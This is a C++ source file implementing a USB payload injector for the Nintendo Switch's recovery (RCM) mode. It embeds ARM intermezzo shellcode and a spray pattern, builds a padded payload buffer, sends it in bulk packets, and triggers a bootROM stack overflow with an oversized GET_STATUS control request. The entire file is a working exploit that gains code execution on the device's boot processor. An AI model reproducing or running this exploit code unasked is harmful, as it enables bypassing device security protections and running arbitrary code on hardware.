#include "rcm.h"

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include <fstream>
#include <filesystem>

#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <linux/usbdevice_fs.h>
#include <linux/usb/ch9.h>
#include <errno.h>

#include <libusb-1.0/libusb.h>

#define RCM_VID 0x0955
#define RCM_PID 0x7321
#define RCM_EP_IN 0x81
#define RCM_EP_OUT 0x01
#define RCM_PACKET_SIZE 0x1000
#define RCM_TIMEOUT 1000
#define SMASH_LENGTH 0x7000
#define MAX_PAYLOAD_LENGTH 0x30298

static const uint8_t INTERMEZZO[] = {
    0x5c, 0x00, 0x9f, 0xe5, 0x5c, 0x10, 0x9f, 0xe5, 0x5c, 0x20, 0x9f, 0xe5, 0x01, 0x20, 0x42, 0xe0,
    0x0e, 0x00, 0x00, 0xeb, 0x48, 0x00, 0x9f, 0xe5, 0x10, 0xff, 0x2f, 0xe1, 0x00, 0x00, 0xa0, 0xe1,
    0x48, 0x00, 0x9f, 0xe5, 0x48, 0x10, 0x9f, 0xe5, 0x01, 0x29, 0xa0, 0xe3, 0x07, 0x00, 0x00, 0xeb,
    0x38, 0x00, 0x9f, 0xe5, 0x01, 0x19, 0xa0, 0xe3, 0x01, 0x00, 0x80, 0xe0, 0x34, 0x10, 0x9f, 0xe5,
    0x03, 0x28, 0xa0, 0xe3, 0x01, 0x00, 0x00, 0xeb, 0x20, 0x00, 0x9f, 0xe5, 0x10, 0xff, 0x2f, 0xe1,
    0x04, 0x30, 0x91, 0xe4, 0x04, 0x30, 0x80, 0xe4, 0x04, 0x20, 0x52, 0xe2, 0xfb, 0xff, 0xff, 0x1a,
    0x1e, 0xff, 0x2f, 0xe1, 0x00, 0xf0, 0x00, 0x40, 0x20, 0x00, 0x01, 0x40, 0x7c, 0x00, 0x01, 0x40,
    0x00, 0x00, 0x01, 0x40, 0x40, 0x0e, 0x01, 0x40, 0x00, 0x70, 0x01, 0x40
};

static const uint8_t SPRAY_PATTERN[] = { 0x00, 0x00, 0x01, 0x40 };

static bool build_payload(const char *path, std::vector<uint8_t> &out) {
    namespace fs = std::filesystem;
    fs::path p(path);

    if (!fs::exists(p) || !fs::is_regular_file(p)) {
        fprintf(stderr, "payload file not found: %s\n", path);
        return false;
    }

    size_t file_size = fs::file_size(p);

    if (file_size < 16384 || file_size > 126296) {
        fprintf(stderr, "payload size looks wrong (%zu bytes), expected 16384-126296\n", file_size);
        return false;
    }

    std::vector<uint8_t> payload_data(file_size);
    std::ifstream f(path, std::ios::binary);
    if (!f.read(reinterpret_cast<char*>(payload_data.data()), file_size)) {
        fprintf(stderr, "failed to read payload file\n");
        return false;
    }

    int total = 4328 + (int)file_size + 8640;
    total += RCM_PACKET_SIZE - (total % RCM_PACKET_SIZE);
    if ((total / RCM_PACKET_SIZE % 2) == 0)
        total += RCM_PACKET_SIZE;

    if (total > MAX_PAYLOAD_LENGTH) {
        fprintf(stderr, "payload too large (%d > %d)\n", total, MAX_PAYLOAD_LENGTH);
        return false;
    }

    out.assign(total, 0);

    out[0] = 0x98;
    out[1] = 0x02;
    out[2] = 0x03;

    memcpy(&out[680], INTERMEZZO, sizeof(INTERMEZZO));

    memcpy(&out[4328], payload_data.data(), 16384);

    for (int i = 0; i < 2160; i++)
        memcpy(&out[20712 + i * 4], SPRAY_PATTERN, 4);

    memcpy(&out[29352], payload_data.data() + 16384, file_size - 16384);

    return true;
}

static int smash_stack(int bus, int addr) {
    char usb_path[64];
    snprintf(usb_path, sizeof(usb_path), "/dev/bus/usb/%03d/%03d", bus, addr);

    int fd = open(usb_path, O_RDWR);
    if (fd < 0) {
        fprintf(stderr, "failed to open %s: %s\n", usb_path, strerror(errno));
        return -1;
    }

    uint8_t buf[SMASH_LENGTH + sizeof(struct usb_ctrlrequest)];
    memset(buf, 0, sizeof(buf));

    struct usb_ctrlrequest *ctrl = (struct usb_ctrlrequest *)buf;
    ctrl->bRequestType = 0x82;
    ctrl->bRequest = USB_REQ_GET_STATUS;
    ctrl->wValue = 0;
    ctrl->wIndex = 0;
    ctrl->wLength = SMASH_LENGTH;

    struct usbdevfs_urb urb;
    memset(&urb, 0, sizeof(urb));
    urb.type = USBDEVFS_URB_TYPE_CONTROL;
    urb.endpoint = USB_DIR_IN | 0;
    urb.buffer = buf;
    urb.buffer_length = sizeof(buf);

    int ret = ioctl(fd, USBDEVFS_SUBMITURB, &urb);
    if (ret != 0) {
        fprintf(stderr, "failed to submit URB: %s\n", strerror(errno));
        close(fd);
        return -1;
    }

    usleep(250000);

    struct usbdevfs_urb *reaped = nullptr;
    ret = ioctl(fd, USBDEVFS_REAPURBNDELAY, &reaped);
    if (ret < 0 && errno == EAGAIN) {
        ioctl(fd, USBDEVFS_DISCARDURB, &urb);
        usleep(40000);
        ioctl(fd, USBDEVFS_REAPURBNDELAY, &reaped);
    }

    close(fd);
    return 0;
}

int rcm_inject(const char *payload_path) {
    std::vector<uint8_t> payload;
    if (!build_payload(payload_path, payload))
        return 1;

    printf("Payload built (%zu bytes, %zu packets)\n",
        payload.size(), payload.size() / RCM_PACKET_SIZE);

    libusb_context *ctx = nullptr;
    if (libusb_init(&ctx) < 0) {
        fprintf(stderr, "libusb init failed\n");
        return 1;
    }

    libusb_device **devs;
    ssize_t cnt = libusb_get_device_list(ctx, &devs);
    if (cnt < 0) {
        fprintf(stderr, "failed to get device list\n");
        libusb_exit(ctx);
        return 1;
    }

    libusb_device *target = nullptr;
    for (ssize_t i = 0; i < cnt; i++) {
        libusb_device_descriptor desc;
        if (libusb_get_device_descriptor(devs[i], &desc) == 0) {
            if (desc.idVendor == RCM_VID && desc.idProduct == RCM_PID) {
                target = devs[i];
                break;
            }
        }
    }

    if (!target) {
        fprintf(stderr, "no RCM device found (is the Switch in RCM mode?)\n");
        libusb_free_device_list(devs, 1);
        libusb_exit(ctx);
        return 1;
    }

    int bus = libusb_get_bus_number(target);
    int addr = libusb_get_device_address(target);
    printf("RCM device found on bus %d, address %d\n", bus, addr);

    libusb_device_handle *handle = nullptr;
    int r = libusb_open(target, &handle);
    if (r != 0) {
        if (r == LIBUSB_ERROR_ACCESS)
            fprintf(stderr, "permission denied — run as root or set udev rules\n");
        else
            fprintf(stderr, "failed to open device: %s\n", libusb_error_name(r));
        libusb_free_device_list(devs, 1);
        libusb_exit(ctx);
        return 1;
    }

    libusb_free_device_list(devs, 1);
    libusb_set_auto_detach_kernel_driver(handle, 1);

    r = libusb_claim_interface(handle, 0);
    if (r != 0) {
        fprintf(stderr, "claim interface failed: %s\n", libusb_error_name(r));
        libusb_close(handle);
        libusb_exit(ctx);
        return 1;
    }

    uint8_t device_id[16];
    int transferred = 0;
    r = libusb_bulk_transfer(handle, RCM_EP_IN, device_id, 16, &transferred, RCM_TIMEOUT);
    if (r != 0 || transferred != 16) {
        fprintf(stderr, "failed to read device ID: %s\n", libusb_error_name(r));
        libusb_release_interface(handle, 0);
        libusb_close(handle);
        libusb_exit(ctx);
        return 1;
    }

    printf("Device ID: ");
    for (int i = 0; i < 16; i++)
        printf("%02x ", device_id[i]);
    printf("\n");

    int num_packets = (int)payload.size() / RCM_PACKET_SIZE;
    for (int i = 0; i < num_packets; i++) {
        transferred = 0;
        r = libusb_bulk_transfer(handle, RCM_EP_OUT,
            &payload[i * RCM_PACKET_SIZE], RCM_PACKET_SIZE,
            &transferred, 5050);
        if (r != 0 || transferred != RCM_PACKET_SIZE) {
            fprintf(stderr, "failed to send payload packet %d/%d: %s\n",
                i + 1, num_packets, libusb_error_name(r));
            libusb_release_interface(handle, 0);
            libusb_close(handle);
            libusb_exit(ctx);
            return 1;
        }
    }

    printf("Payload sent (%d packets), smashing stack...\n", num_packets);

    libusb_release_interface(handle, 0);
    libusb_close(handle);
    libusb_exit(ctx);

    int smash_ret = smash_stack(bus, addr);
    if (smash_ret != 0) {
        fprintf(stderr, "stack smash failed\n");
        return 1;
    }

    printf("Done! Payload injected successfully\n");
    return 0;
}